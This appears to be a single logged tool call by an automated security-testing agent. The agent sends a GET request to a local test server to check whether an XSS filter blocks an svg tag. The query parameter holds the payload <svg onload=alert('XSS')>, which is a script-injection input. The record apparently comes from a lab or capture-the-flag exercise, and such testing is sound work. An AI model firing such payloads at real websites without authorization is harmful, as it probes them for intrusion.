# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 确认svg标签是否被过滤或可执行","directly_call_identifier":"probe_svg_tag_filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003csvg onload=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32801/page"}}
```

